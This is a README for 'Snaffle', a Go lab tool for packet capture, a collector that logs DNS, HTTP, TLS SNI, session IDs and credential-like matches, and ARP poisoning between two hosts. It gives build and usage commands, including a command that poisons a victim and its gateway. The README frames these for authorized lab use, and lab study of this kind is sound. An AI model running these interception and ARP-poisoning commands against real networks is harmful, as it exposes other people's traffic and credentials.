# Snaffle

Snaffle captures network frames in a lab, saves them as PCAP files, and optionally sends them to a collector for storage and basic traffic inspection. It can also perform temporary ARP poisoning between two IPv4 hosts on the same lab network so their traffic passes through a forwarding machine.

**Use it only on systems and networks you own or are explicitly authorized to test.** Packet capture can expose sensitive data, and ARP poisoning changes other hosts' neighbor tables.

## What each program does

| Program | What it does |
|---|---|
| `snaffle sniff` | Captures frames with libpcap. Writes a local PCAP, streams frames to a collector, or does both. |
| `snaffle collect` | Receives frames, writes one PCAP per connection, reassembles bounded TCP streams, and logs DNS names, HTTP requests, TLS SNI and session IDs, and credential-like keyword matches. |
| `snaffle arp` | Resolves two lab hosts, sends forged ARP replies until stopped, then attempts to restore the original mappings. It does not enable IP forwarding automatically. |
| `snaffle ifaces` | Lists libpcap interfaces and their addresses. |
| `selftest` | Sends a synthetic HTTP frame to a collector. No root or live capture is needed. |
| `crackxor` | Practices single-byte/repeating-XOR analysis and AES-ECB/CBC decryption with a known key. Frequency-analysis output is explicitly a guess. |

Snaffle does **not** decrypt HTTPS, crack TLS, guarantee credential detection, or provide a complete endpoint TCP-stack emulator. See [Limitations](docs/limitations.md).

## Build

Install Go and libpcap development headers.

```bash
# Fedora
sudo dnf install -y golang libpcap-devel

# Debian/Ubuntu
sudo apt-get install -y golang libpcap-dev
```

Build all three programs:

```bash
make build
```

Or build them directly:

```bash
go build -o snaffle ./cmd/snaffle
go build -o selftest ./cmd/selftest
go build -o crackxor ./cmd/crackxor
```

## Quick start without root

Start a local collector:

```bash
./snaffle collect -l 127.0.0.1:4444 -o loot
```

Send the synthetic test frame from another terminal:

```bash
./selftest -a 127.0.0.1:4444
```

The collector writes a PCAP under `loot/` and logs an HTTP request and a heuristic `password` match. Stop both programs with **Ctrl-C**.

## Common commands

```bash
# List capture interfaces
./snaffle ifaces

# Capture only to a local PCAP
sudo ./snaffle sniff -i eth0 -f 'tcp port 80' -w capture.pcap

# Capture and stream to a collector
sudo ./snaffle sniff -i eth0 -a 192.168.56.10:4444 -f 'tcp or udp'

# Run a collector on the lab interface
./snaffle collect -l 192.168.56.10:4444 -o loot

# Poison a victim and its gateway/server on one IPv4 subnet
# Enable and restore IP forwarding separately as described in LAB_GUIDE.md.
sudo ./snaffle arp -i eth0 -t 192.168.56.20 -g 192.168.56.30 -p 2s
```

`-f` accepts a standard BPF filter. When streaming, Snaffle appends exclusions for the collector's addresses to reduce capture feedback loops. If `-w` already exists, Snaffle creates a new session-specific file instead of overwriting it. Reconnects also create new files.

Live capture and ARP normally require root or suitable capture capabilities. Collector and self-test operation does not.

## Transport security

Plain TCP is the default for simple local labs. Optional TLS uses Go's standard `crypto/tls` with TLS 1.2 or newer.

```bash
# Collector with a server certificate
./snaffle collect -l 192.168.56.10:4444 -o loot \
  -tls-cert server-cert.pem -tls-key server-key.pem

# Sniffer authenticating that server through a lab CA
sudo ./snaffle sniff -i eth0 -a collector.lab:4444 \
  -tls-ca lab-ca.pem -tls-server-name collector.lab
```

For mutual TLS, add `-tls-client-ca lab-ca.pem` to the collector and `-tls-cert`/`-tls-key` to the sniffer. `-tls` enables TLS with system trust roots. `-tls-insecure` explicitly disables server verification for disposable lab certificates.

The optional `-k` flag applies repeating-XOR obfuscation to frame payloads. **It is not encryption or authentication** and is not a substitute for TLS.

## Reliability and resource limits

- Versioned, strictly validated messages with size and sequence checks.
- Short read/write handling and connection deadlines.
- Bounded concurrent collector connections and per-session PCAP sizes.
- TCP sequence-aware reassembly with flow count, per-flow, per-stream, and total per-session buffer limits plus idle expiration.
- Out-of-order segment and retransmission handling.
- Nanosecond PCAP timestamps and preserved original wire lengths.
- Exclusive, collision-resistant PCAP creation.
- Graceful collector shutdown and ARP restoration attempts after cancellation or poisoning errors.

Defaults are intended for small labs, not unbounded production traffic. Use `snaffle <command> -h` to view all limits and options. Successful ARP restoration transmission is not proof that another host updated its cache; verify with `ip neigh`.

## Tests

```bash
go test ./...
go test -race ./...
go vet ./...
make fuzz-smoke
```

The suite covers malformed protocol data, TLS and DNS parsing, split/out-of-order/retransmitted TCP streams, PCAP round trips, collector lifecycle, TLS authentication, XOR/AES vectors, and ARP packet failures. Live interface behavior still requires the VM lab.

See [Testing](docs/testing.md) for integration and fuzz commands.

## Documentation

- [LAB_GUIDE.md](LAB_GUIDE.md) — reproducible Fedora three-VM lab and cleanup.
- [Architecture](docs/architecture.md) — package responsibilities and data flow.
- [Protocol](docs/protocol.md) — version 1 wire specification.
- [Testing](docs/testing.md) — unit, integration, fuzz, and live checks.
- [Limitations](docs/limitations.md) — what the tool cannot detect or guarantee.
- [crackxor](docs/crackxor.md) — helper behavior and examples.

## License

MIT. See [LICENSE](LICENSE).
